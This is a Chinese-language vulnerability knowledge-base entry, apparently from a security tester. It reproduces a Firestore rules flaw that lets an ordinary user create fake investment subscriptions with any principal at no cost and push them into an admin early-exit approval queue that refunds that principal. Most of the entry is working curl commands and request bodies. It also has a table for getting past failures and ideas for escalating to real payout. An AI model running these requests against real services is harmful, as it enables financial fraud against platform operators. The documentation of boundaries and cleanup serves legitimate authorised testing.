# Firestore earnSubscriptions：create 不校验本金扣款 / principal / status → 普通用户伪造理财单并投进管理端 Exit 审批队列

同族条目（同一套 Firestore 规则缺失，不同集合、不同验证链路，可横向套用写法）：
- kb#747 `firestore-withdrawals-create-status-unchecked-self-approve`：withdrawals create 可自写 approved/paid（自审批）
- kb#632 `firestore-rules-auth-user-insert-withdrawals-pending-payout`：withdrawals 可直插 pending 绕过云函数余额校验
- kb#770 deposits 审核队列投毒、kb#756 transfers 伪造 P2P 流水、kb#778 verifications 伪造 KYC、kb#768 balance_history 伪造流水、kb#631 PATCH 自己 users 自增 balance

本条是**资金侧最接近「钱能出」的一条**：不靠伪造状态自审批，而是**伪造一条返本金工单，让真正的管理员点 Approve**。
但必须如实标注边界：**没有发生实际入金**（见 §四）。

## 一、前置条件
1. 前端可取 Firebase Web 配置：`/__/firebase/init.json`、`init.js` 或主 bundle 的 `firebaseConfig` → `projectId` + 公开 web `apiKey`（响应当场取，本条目不存原值）。
2. 项目开放 Email/Password 自助注册（`accounts:signUp` 不返回 `OPERATION_NOT_ALLOWED`）；或已有普通账号可 `accounts:signInWithPassword` 登录。
3. **账号余额无要求**：实测 balance=0 的干净域账号同样成立——create 根本不做本金校验。
4. 已知自身 `localId`（uid）/ 邮箱，及一条管理端 Earn 页的审批动作语义：
   - 管理端 chunk（本例 `Admin-<hash>.js`）里 `Earn` 页 Exit Request 列表按 `status === 'early_exit_requested'` 过滤；
   - Approve 按钮 `fetch('https://us-central1-<PID>.cloudfunctions.net/approveEarlyExit', {method:'POST', headers:{Authorization: Bearer <adminToken>}, body: JSON.stringify({subscriptionId: doc.id})})`；
   - 文案为 `Return ${principal} ${currency} principal ... returned to their wallet immediately`；
   - 即：**云函数只读文档里的 `principal` 字段返钱，不看扣款凭证、不看单据真伪**。
5. 客户端申购流程是「先扣 users.balance，再写 earnSubscriptions」——本条要证明的是**服务端没有校验这笔扣款真的发生过**，并非在验证逻辑层之外。

## 二、复现（Firestore REST v1）

```bash
PID='<projectId>'; KEY='<public web apiKey>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"

# 1) 自助注册普通账号（role=client，无任何管理员权限）
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<new>@example.com","password":"<pw>","returnSecureToken":true}'
# 200 -> {"localId":"<B_UID>","idToken":"<B_IDT>"}
UID_='<B_UID>'; IDT='<B_IDT>'

# 2) 基线余额（记下来，后面做前后对照；0 也是有效基线）
curl -sS "$BASE/documents/users/$UID_" -H "Authorization: Bearer $IDT"
# 200 -> fields.balance.doubleValue = 100（示例值；实测可为 0 且依然成立）

# 3) 核心①：零成本自建大额理财单
curl -sS -X POST "$BASE/documents/earnSubscriptions" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' -d '{
  "fields":{
    "userId":{"stringValue":"<B_UID>"},
    "email":{"stringValue":"<new>@example.com"},
    "planId":{"stringValue":"QA9001"},
    "currency":{"stringValue":"USDT"},
    "principal":{"doubleValue":1000},
    "dailyReturn":{"doubleValue":5},
    "days":{"integerValue":"30"},
    "startDate":{"timestampValue":"2026-11-05T03:52:11Z"},
    "endDate":{"timestampValue":"2026-12-05T03:52:11Z"},
    "status":{"stringValue":"active"},
    "createdAt":{"timestampValue":"2026-11-05T03:52:11Z"},
    "creditedDays":{"arrayValue":{"values":[]}},
    "totalCredited":{"doubleValue":0}
  }}'
# 200 -> {"name":".../documents/earnSubscriptions/<DOCID1>"}
# 关键：principal=1000 是验证者自选，服务端没有从 balance 里扣 1000

# 4) 前后对照：余额未变
curl -sS "$BASE/documents/users/$UID_" -H "Authorization: Bearer $IDT"
# 200 -> fields.balance.doubleValue 仍为 100

# 5) 核心②：create 时直接把状态写成「待审批退出」，一次性进管理端队列
curl -sS -X POST "$BASE/documents/earnSubscriptions?documentId=QA9001-EXIT-1" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' -d '{
  "fields":{
    "userId":{"stringValue":"<B_UID>"},
    "email":{"stringValue":"<new>@example.com"},
    "planId":{"stringValue":"QA9001-EXIT"},
    "currency":{"stringValue":"USDT"},
    "principal":{"doubleValue":1},
    "dailyReturn":{"doubleValue":1},
    "days":{"integerValue":"30"},
    "startDate":{"timestampValue":"2026-11-07T03:55:36Z"},
    "endDate":{"timestampValue":"2026-12-07T03:55:36Z"},
    "status":{"stringValue":"early_exit_requested"},
    "earlyExitRequestedAt":{"timestampValue":"2026-11-10T03:55:36Z"},
    "earlyExitRequestedBy":{"stringValue":"<B_UID>"},
    "creditedDays":{"arrayValue":{"values":[]}},
    "totalCredited":{"doubleValue":0}
  }}'
# 200 -> fields.status = early_exit_requested, principal = 1

# 6) 回读确认真落库
curl -sS "$BASE/documents/earnSubscriptions/QA9001-EXIT-1" -H "Authorization: Bearer $IDT"

# 7) 对照组：事后 PATCH status 应被拦（定位缺口在 create 分支）
curl -sS -X PATCH "$BASE/documents/earnSubscriptions/QA9001-EXIT-1?updateMask.fieldPaths=status" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"status":{"stringValue":"early_exit_requested"}}}'
# 实测 403 PERMISSION_DENIED

# 8) 边界对照（写入按 auth.uid 自指绑定）
#    userId 改成第二个自有 uid -> 403 PERMISSION_DENIED
#    DELETE 自己刚建的伪单 -> 403 PERMISSION_DENIED（残留，需甲方清理）

# 9) 管理端语义取证（静态）
#    curl -sS https://<TARGET>/assets/Admin-<hash>.js | grep -n "early_exit_requested\|approveEarlyExit"
#    -> filter(e=>e.status==="early_exit_requested") / fetch('.../approveEarlyExit', {body:{subscriptionId}})
```

### 请求形状（原始）
```
POST /v1/projects/<PID>/databases/(default)/documents/earnSubscriptions?documentId=<attacker-chosen-id>&key=<KEY>
Authorization: Bearer <B idToken>
Content-Type: application/json
{"fields":{"userId":{"stringValue":"<B_UID>"},"principal":{"doubleValue":1000}, ... ,"status":{"stringValue":"early_exit_requested"}, ...}}
```
可选 `?documentId=` 自选 ID，便于后续引用与清理。

## 三、判据（四条同时满足才算成立）
1. **create 200 且字段原样落库**：回包 `name` 带新 DOCID，`fields.principal` / `fields.status` 未被服务端归一化。
2. **零成本**：创建前后 `GET users/{B}.balance` 完全一致，说明服务端没有强制扣本金，`principal` 也不与任何扣款记录绑定（余额 0 的账号同样能建 principal=1 的单）。
3. **状态可直接写进审批队列**：`status=early_exit_requested` 在 create 阶段被接受，而**同一文档的 PATCH 被 403**——精确定位为 create 规则缺字段校验，而非规则整体缺失。
4. **管理端按该状态取数并据 principal 返钱**：Admin chunk 里过滤条件、approveEarlyExit 调用与提示文案三处对齐。

## 四、资金面边界（重要，别夸大成「已出款」）
实测状态（2026-11-10 03:46–03:56 UTC，及 2026-11-11 05:07 UTC 复测）：

| 环节 | 结果 | 原文/证据 |
|---|---|---|
| 伪造 active 理财单 | ✅ 200，`principal=1000/dailyReturn=5` | 前/后 balance 均 100 |
| 伪造 `early_exit_requested` 单进管理端队列 | ✅ 200，回读同值 | 同一文档 PATCH status → 403；DELETE → 403（残留） |
| balance=0 干净账号操作 | ✅ 200 | create 前/后 users/{self}.balance 均 0 |
| 跨用户 userId 写入 | ❌ 403 | 写入绑定 auth.uid，不能替他人挂单 |
| 自动日收益入账 `creditEarnProfits` | ❌ 500 / 503，余额无变化 | `HTTP 500 <title>500 Server Error</title>`；另一账号 `503 service not available yet` |
| `approveEarlyExit` | ⛔ 需管理员 idToken，未执行 | 函数语义=按文档 principal 返钱包并置 completed |

**结论定性**：这是一条**待管理员点击的一次性入金**（attacker-controlled principal → admin action → 入账），不是已完成的自动出款。
落地上限取决于运营是否会盲目批 Exit 请求；要进一步推到「钱能出」，需要：
- 拿到管理员会话/令牌（另找管理端弱点），或
- 找到不需要人工的触发器/定时任务读取 earnSubscriptions 并返本金，或
- 观察管理端是否有批量 Approve 或自动批准阈值。

## 五、失败时的常见原因
| 现象 | 原因 / 应对 |
|---|---|
| create 403 PERMISSION_DENIED | create 规则已加白名单（如 `status=='active'`、`principal` 须存在于服务端扣款记录）；退化为只能插 active 再等日收益 |
| 200 但管理端 Exit 列表不显示 | status 字符串必须精确 `early_exit_requested`；且前端常按 `earlyExitRequestedAt` 或 `createdAt` 排序/渲染，缺字段会被过滤掉 |
| 200 但 principal 被改写 | 服务端有归一化/云函数兜底，此面不成立，改查 PATCH 或云函数入口 |
| 400 INVALID_ARGUMENT | 类型错：金额用 `doubleValue`、整数用 `integerValue`（值仍是字符串）、时间用 `timestampValue`（RFC3339）、数组用 `arrayValue.values[]` |
| 404 NOT_FOUND | 路径漏 `databases/(default)`（括号必须保留）或集合名大小写错 |
| signUp OPERATION_NOT_ALLOWED | 注册关闭；改用站点已有普通账号登录拿 idToken，或 Anonymous 登录 |
| 回读 403 但 create 200 | create 规则允许写、read 规则限本人/管理员；只要写成功且管理端能读到即成立，回读可用管理员侧旁证替代 |
| 用他人 uid 写入 403 | 规则含 `request.resource.data.userId == request.auth.uid`；只能伪造自己的单 |

## 六、清洗与合规
create 会在生产库真实写入理财单，并让运营后台出现待审批条目。验证后记录 DOCID 交甲方删除；**不要反复造单**，避免污染审批队列与对账数据。报告中金额用最小可证伪值（如 principal=1）优于 1000，减少误批风险。
注意：写入方**没有 DELETE 权限**（实测 403），伪单只能由管理员/甲方侧清理——这也是为什么必须记录 DOCID。

## 七、复测记录（2026-11-11，build 2.1.3）
在另一轮独立任务中，用新注册的干净域账号（users/{self}.balance=0、role=client）复测同一路径：

- `POST .../documents/earnSubscriptions?documentId=<自选ID>`，body 含 `principal=1`、`status=early_exit_requested`、`earlyExitRequestedAt/By`、`creditedDays=[]`、`totalCredited=0` → **HTTP 200**，回包 `name` 指向新文档；
- 同 token `GET` 该文档 → `status=early_exit_requested`、`principal=1`，未被归一化；
- create 前/后 `GET users/{self}` → `balance` 均 `doubleValue=0`：**余额 0 也能伪造，principal 纯客户端自选**；
- `userId=<另一自有 uid>` 的同类 create → **403**（仅自指）；
- `DELETE` 该文档 → **403**（伪单残留审批队列）；
- 当前 build 管理端 `Admin-<hash>.js`：`filter(_ => _.status==='active' || _.status==='early_exit_requested')` 渲染，`early_exit_requested` 显示 "Exit Req." 徽标并带 Approve 按钮 → `fetch('.../approveEarlyExit', {method:'POST', body:{subscriptionId}})`，提示按文档 principal 返还钱包。语义与上一 build 一致。

结论：该规则缺失在多次 build 更迭后仍然存在，属稳定缺陷而非一次性配置错误。